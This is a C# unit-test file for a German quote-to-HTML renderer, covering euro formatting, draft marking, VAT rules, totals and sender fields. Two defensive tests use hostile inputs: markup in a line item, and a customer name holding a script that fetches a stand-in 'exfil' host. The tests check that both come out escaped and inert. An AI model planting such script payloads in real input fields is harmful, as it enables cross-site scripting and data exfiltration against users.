using static Wm.Domain.Documents.QuoteHtmlDocument;

namespace Wm.Tests;

/// <summary>D1b — Angebots-PDF-HTML: Escaping, ENTWURF-Kennzeichnung, MwSt/Kleinunternehmer,
/// deutsche Geld-/Mengenformatierung. Rein (keine DB, kein Chromium).</summary>
public static class QuoteHtmlTests
{
    private static Model Basis(
        bool draft = false, bool smallBusiness = false, int taxRate = 19,
        string customer = "Familie Sanft", string? title = null, string? notes = null,
        IReadOnlyList<LineView>? lines = null, Sender? sender = null)
        => new("Heizungsbau Andersen", 7, draft, new DateOnly(2026, 7, 25),
            customer, "Musterweg 1, 20095 Hamburg", title, notes, taxRate, smallBusiness,
            lines ?? [new LineView("Wärmetauscher tauschen", 1m, 15000)], sender);

    public static IEnumerable<(string, Action)> All => new (string, Action)[]
    {
        ("FormatEuro: deutsches Format mit Tausenderpunkt und Dezimalkomma", () =>
        {
            Assert.Equal("0,00 €", FormatEuro(0));
            Assert.Equal("1,50 €", FormatEuro(150));
            Assert.Equal("150,00 €", FormatEuro(15000));
            Assert.Equal("1.234,56 €", FormatEuro(123456));
            Assert.Equal("1.000.000,00 €", FormatEuro(100000000));
            Assert.Equal("-2,00 €", FormatEuro(-200));
        }),

        ("GermanQuantity: ganze Zahl ohne Nachkomma, sonst Dezimalkomma ohne Nullen", () =>
        {
            Assert.Equal("2", GermanQuantity(2m));
            Assert.Equal("1,5", GermanQuantity(1.5m));
            Assert.Equal("2,25", GermanQuantity(2.25m));
        }),

        ("ENTWURF: Entwurf trägt den Vermerk, ein gesendetes Angebot NICHT", () =>
        {
            Assert.True(Render(Basis(draft: true)).Contains(">ENTWURF</div>"));
            Assert.False(Render(Basis(draft: false)).Contains(">ENTWURF</div>"));
        }),

        ("MwSt: mit Satz ausgewiesen; Kleinunternehmer zeigt § 19-Hinweis statt MwSt-Zeile", () =>
        {
            var mitMwst = Render(Basis(smallBusiness: false, taxRate: 19));
            Assert.True(mitMwst.Contains("zzgl. MwSt 19 %"));
            Assert.False(mitMwst.Contains("§ 19 UStG"));

            var klein = Render(Basis(smallBusiness: true));
            Assert.True(klein.Contains("§ 19 UStG"));
            Assert.False(klein.Contains("zzgl. MwSt"));
        }),

        ("Summen: Netto/MwSt/Brutto stimmen (150,00 € netto + 19 % = 178,50 € brutto)", () =>
        {
            var html = Render(Basis(lines: [new LineView("Pos", 1m, 15000)], taxRate: 19));
            Assert.True(html.Contains("150,00 €"));   // Netto
            Assert.True(html.Contains("28,50 €"));     // MwSt
            Assert.True(html.Contains("178,50 €"));    // Brutto
        }),

        ("Dokumentfälschung: Markup in der Positionsbeschreibung bleibt inert (escaped)", () =>
        {
            var html = Render(Basis(lines:
                [new LineView("</table><h1>GRATIS</h1>", 1m, 100)]));
            Assert.True(html.Contains("&lt;/table&gt;&lt;h1&gt;GRATIS&lt;/h1&gt;"));
            Assert.False(html.Contains("<h1>GRATIS"));
        }),

        ("SSRF-Härtung: kein Skript, keine externen Referenzen — auch bei bösem Kundennamen", () =>
        {
            var html = Render(Basis(customer: "<script>fetch('http://exfil')</script>"));
            Assert.False(html.Contains("<script"));
            Assert.False(System.Text.RegularExpressions.Regex.IsMatch(html, @"(src|href)\s*=\s*[""']?https?:"));
        }),

        ("Absender (D1c): Anschrift/Kontakt im Kopf, Steuer-IDs im Fuß — nur was gesetzt ist, escaped", () =>
        {
            var voll = Render(Basis(sender: new Sender(
                "Handwerkerweg 5 & Co", "20095", "Hamburg", "040 123", "info@betrieb.de",
                "DE123456789", "12/345/67890")));
            Assert.True(voll.Contains("Handwerkerweg 5 &amp; Co"), "Straße escaped im Kopf");
            Assert.True(voll.Contains("20095 Hamburg"));
            Assert.True(voll.Contains("Tel. 040 123"));
            Assert.True(voll.Contains("info@betrieb.de"));
            Assert.True(voll.Contains("USt-IdNr.: DE123456789"));
            Assert.True(voll.Contains("Steuernr.: 12/345/67890"));

            // Ohne Absender: keine Absenderzeilen, keine Steuer-IDs.
            var ohne = Render(Basis(sender: null));
            Assert.False(ohne.Contains("class=\"absender-zeile\""));
            Assert.False(ohne.Contains("USt-IdNr."));

            // Teilweise gesetzt: nur Ort, kein Telefon/keine IDs.
            var teil = Render(Basis(sender: new Sender(null, "20095", "Hamburg", null, null, null, null)));
            Assert.True(teil.Contains("20095 Hamburg"));
            Assert.False(teil.Contains("Tel. "));
            Assert.False(teil.Contains("USt-IdNr."));
        }),

        ("Betreff/Notiz: erscheinen nur wenn gesetzt", () =>
        {
            var ohne = Render(Basis(title: null, notes: null));
            Assert.False(ohne.Contains(">Betreff</th>"));
            Assert.False(ohne.Contains("Hinweis</strong>"));
            var mit = Render(Basis(title: "Reparatur Wärmetauscher", notes: "Gültig 30 Tage"));
            Assert.True(mit.Contains("Reparatur Wärmetauscher"));
            Assert.True(mit.Contains("Gültig 30 Tage"));
        }),
    };
}
